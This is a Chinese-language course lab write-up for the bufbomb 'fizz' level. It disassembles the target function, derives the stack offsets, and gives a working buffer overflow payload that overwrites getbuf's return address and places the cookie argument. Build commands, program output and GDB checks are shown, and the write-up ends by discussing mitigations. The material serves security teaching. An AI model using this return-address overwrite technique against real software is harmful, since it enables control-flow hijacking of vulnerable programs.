# fizz（必做）：fizz 的整数参数从哪里来？

[实验五 2.2](../实验五.pdf)的 Level 1 要求在 `getbuf` 返回后进入 `fizz`，并且让 `fizz(int val)` 收到的 `val` 等于当前 userid 的 cookie。上一关已经量过：`test` 在 `0x804957f` 调用 `getbuf`，正常返回地址是 `0x8049584`；`getbuf` 的缓冲区从 `$ebp-0x67` 开始，返回地址在偏移 107 的位置。这一关要在返回地址后面再安排一个参数。命令都在 `labs/lab05` 目录运行。

## 先看 fizz 读哪个位置的值

```sh
objdump -M att --no-show-raw-insn --disassemble=fizz materials/bufbomb
```

```asm
08049402 <fizz>:
 8049402: push   %ebp
 8049403: mov    %esp,%ebp
 8049405: sub    $0x8,%esp
 8049408: mov    0x8(%ebp),%edx
 804940b: mov    0x804d1a0,%eax
 8049410: cmp    %eax,%edx
 8049412: jne    8049436 <fizz+0x34>
 8049414: sub    $0x8,%esp
 8049417: push   0x8(%ebp)
 804941a: push   $0x804b062
 804941f: call   8049060 <printf@plt>
 8049424: add    $0x10,%esp
 8049427: sub    $0xc,%esp
 804942a: push   $0x1
 804942c: call   8049dbb <validate>
 8049431: add    $0x10,%esp
 8049434: jmp    8049449 <fizz+0x47>
 8049436: sub    $0x8,%esp
 8049439: push   0x8(%ebp)
 804943c: push   $0x804b080
 8049441: call   8049060 <printf@plt>
 8049446: add    $0x10,%esp
 8049449: sub    $0xc,%esp
 804944c: push   $0x0
 804944e: call   8049130 <exit@plt>
```

`fizz` 的 `mov 0x8(%ebp),%edx` 把它的第一个参数 `val` 读进 `%edx`；`mov 0x804d1a0,%eax` 把全局 cookie 读进 `%eax`。`cmp %eax,%edx` 比较这两个值：相等时零标志为 1，`jne` 不会跳走，于是执行 `0x8049414` 之后的成功分支。成功分支把 `0x804b062` 处的格式串 `"Fizz!: You called fizz(0x%x)\n"` 和 `0x8(%ebp)` 中的 `val` 传给 `printf`，然后以参数 1 调用 `validate`。不相等时走 `0x8049436`，打印 `0x804b080` 处的 `"Misfire: You called fizz(0x%x)\n"`。两条路最后都执行 `exit(0)`，所以退出状态不能说明是否通过，要看 `Fizz!` 还是 `Misfire`，以及有没有 `VALID`。

## cookie 的值怎么确定

这一关的参照值是当前 userid 的 cookie。运行：

```sh
./materials/makecookie 20241003223
```

```text
0x6a64d17e
```

这和 `bufbomb -u 20241003223` 启动时打印的 `Cookie:` 相同，也正是 `0x804d1a0` 处的值。`--cookie` 后面要写的就是它。

## 返回地址后面的两个槽分别是调用返回地址和 val

`getbuf` 的 `ret` 弹出返回地址后，`%esp` 指向旧 `%ebp+8`。这时让它跳到缓冲区里的机器码，由机器码跳去 `fizz`，还是让 `getbuf` 直接返回到 `fizz` 也可以——本关采用后一种。关键是 `fizz` 的 `push %ebp; mov %esp,%ebp` 会改变 `%ebp` 的基准。

设 `getbuf` 的帧指针为旧 `%ebp`。`ret` 跳到 `fizz` 时 `%esp` 等于旧 `%ebp+8`；`push %ebp` 把 `%esp` 减到旧 `%ebp+4`，`mov %esp,%ebp` 把新的 `%ebp` 设为旧 `%ebp+4`。因此 `fizz` 的 `0x8(%ebp)` 是旧 `%ebp+12`，而 `0x4(%ebp)` 是旧 `%ebp+8`：

- 偏移 107–110 放 `fizz` 的入口 `0x08049402`，按小端序是 `02 94 04 08`。
- 偏移 111–114 是 `fizz` 的返回地址槽。`fizz` 的两个分支都调用 `exit(0)`，不会返回到这里，所以填 0。
- 偏移 115–118 是 `0x8(%ebp)` 读到的 `val`，应填 cookie `0x6a64d17e` 的小端字节 `7e d1 64 6a`。

以缓冲区首字节为偏移 0，[make_payload.py](make_payload.py) 拼出的布局是：

| 偏移 | 内容 |
|---:|---|
| 0–106 | 107 个 `0x41` |
| 107–110 | `02 94 04 08`（`fizz` 入口） |
| 111–114 | `00 00 00 00`（占位返回地址） |
| 115–118 | `7e d1 64 6a`（`val = cookie`） |

这些零字节也能写进栈：`Gets` 使用 `getc` 逐个读字节，只在换行或文件结束时停止，不把输入中的零看作字符串结尾；`hex2raw` 会把文本 `00` 变成真正的零字节。

## 用原程序确认

[make_payload.py](make_payload.py) 是在偏移 107 后依次追加 `FIZZ`、一个 0 和 `args.cookie`。推完之后，可以这样生成并运行：

```sh
make -B build/t02-fizz.hex
materials/hex2raw < build/t02-fizz.hex > /tmp/lab05-fizz.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-fizz.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Fizz!: You called fizz(0x6a64d17e)
VALID
NICE JOB!
exit=0
```

`Fizz!` 后打印的值等于 cookie，随后出现 `VALID` 和 `NICE JOB!`，说明 `fizz` 的 `cmp` 走了相等分支并调用了 `validate(1)`。把 `--cookie` 改成 `0x6a64d17f` 生成一份输入，同一个 userid 下会打印 `Misfire: You called fizz(0x6a64d17f)`，进程仍然以 0 退出，却没有 `VALID`。可见 `fizz` 确实检查了值，问题在于这个值来自一段能被 `getbuf` 越界写入改掉的栈内存。

原题示例的 userid `0809NJU064` 对应的 cookie 是 `0x420e0c1b`；用该 cookie 另外生成输入也能通过这一关。仓库把当前学号 `20241003223` 作为全部 Lab5 关卡的默认 userid。

## 在 GDB 里看参数落在正确的位置

```gdb
set pagination off
break *0x8049c50
break *0x8049408
run -u 20241003223 < /tmp/lab05-fizz.raw
x/3wx $ebp+4
continue
p/x *(unsigned int*)($ebp+8)
p/x *(unsigned int*)0x804d1a0
si
si
p/x $edx
p/x $eax
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049402	0x00000000	0x6a64d17e
Breakpoint 2, 0x08049408 in fizz ()
$1 = 0x6a64d17e
$2 = 0x6a64d17e
0x0804940b in fizz ()
0x08049410 in fizz ()
$3 = 0x6a64d17e
$4 = 0x6a64d17e
```

第一个断点在 `Gets` 返回后，从 `$ebp+4` 开始读出的三个四字节依次是 `fizz` 入口、占位的返回地址和参数。第二个断点在 `fizz` 的 `0x8049408`，读 `$ebp+8` 得到 `0x6a64d17e`，与 `0x804d1a0` 处的 cookie 相同；执行两次 `si` 后 `%edx` 和 `%eax` 也都是这个值，接下来的 `cmp` 会走相等分支。

## 有了值检查，为什么还会被绕过

`getbuf` 仍使用不检查长度的 `Gets`，而 `fizz` 的 `val` 正好位于返回地址之后的栈槽。只保留 `val == cookie` 的检查，不能阻止别人一并安排返回地址和参数。要堵住根因，应把 `Gets` 换成有长度限制的输入函数并检查实际长度；栈金丝雀能在函数返回前发现返回地址、旧 `%ebp` 被改写；PIE 和 ASLR 会让写死的绝对地址失效。这里跳转到的是程序已有的 `fizz`，不在栈上执行新指令，所以单靠 NX 不能挡住这条路线。

[源码](make_payload.py) · [配套说明](../details/t02-fizz.md) · [上题](../t01-smoke/README.md) · [实验目录](../README.md)
